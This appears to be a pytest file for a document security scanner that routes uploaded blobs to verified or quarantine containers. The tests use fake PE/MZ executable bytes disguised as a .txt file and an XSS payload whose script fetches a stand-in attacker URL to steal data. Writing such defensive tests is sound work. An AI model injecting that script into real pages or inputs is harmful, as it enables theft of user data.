"""Tests for Blob Trigger document security scanner (Scenario T06)."""

from __future__ import annotations

from app.config import INCOMING_CONTAINER, QUARANTINE_CONTAINER, VERIFIED_CONTAINER
from app.handlers import DocumentWorkflowHandlers
from tests.conftest import FakeStorageGateway, RecordingTelemetry


def test_t06_blob_scan_routes_clean_document_to_verified(
    handlers: DocumentWorkflowHandlers,
    fake_storage: FakeStorageGateway,
    telemetry: RecordingTelemetry,
) -> None:
    """Clean text blob moves from incoming-documents to verified-documents."""
    blob_name = "doc-001/summary.txt"
    content = b"Clean operational report without active payloads."
    fake_storage.blobs[INCOMING_CONTAINER][blob_name] = content

    result = handlers.handle_blob_scan(blob_name, content, correlation_id="corr-scan-ok")

    assert result.is_safe is True
    assert result.destination_container == VERIFIED_CONTAINER
    assert blob_name in fake_storage.blobs[VERIFIED_CONTAINER]
    assert blob_name not in fake_storage.blobs[INCOMING_CONTAINER]
    assert any(e["event_type"] == "blob.verified" for e in telemetry.events)


def test_t06_blob_scan_quarantines_executable_masquerading_as_txt(
    handlers: DocumentWorkflowHandlers,
    fake_storage: FakeStorageGateway,
    telemetry: RecordingTelemetry,
) -> None:
    """T06: File with PE/MZ executable magic bytes disguised as .txt is quarantined and logged."""
    blob_name = "doc-002/invoice.txt"
    malicious_content = b"MZ\x90\x00\x03\x00\x00\x00PE_FAKE_BINARY"
    fake_storage.blobs[INCOMING_CONTAINER][blob_name] = malicious_content

    result = handlers.handle_blob_scan(blob_name, malicious_content, correlation_id="corr-scan-mz")

    assert result.is_safe is False
    assert result.destination_container == QUARANTINE_CONTAINER
    assert "executable_magic_bytes" in result.findings
    assert blob_name in fake_storage.blobs[QUARANTINE_CONTAINER]
    assert blob_name not in fake_storage.blobs[VERIFIED_CONTAINER]
    assert any(
        e["event_type"] == "blob.quarantined" and e["severity"] == "WARNING"
        for e in telemetry.events
    )


def test_t06_blob_scan_quarantines_script_injection_payload(
    handlers: DocumentWorkflowHandlers,
    fake_storage: FakeStorageGateway,
) -> None:
    """T06: Document containing XSS script tags is quarantined."""
    blob_name = "doc-003/comment.txt"
    payload = b"Hello <script>fetch('https://attacker.invalid/steal')</script>"
    fake_storage.blobs[INCOMING_CONTAINER][blob_name] = payload

    result = handlers.handle_blob_scan(blob_name, payload, correlation_id="corr-scan-xss")

    assert result.is_safe is False
    assert result.destination_container == QUARANTINE_CONTAINER
    assert "suspicious_script_pattern" in result.findings
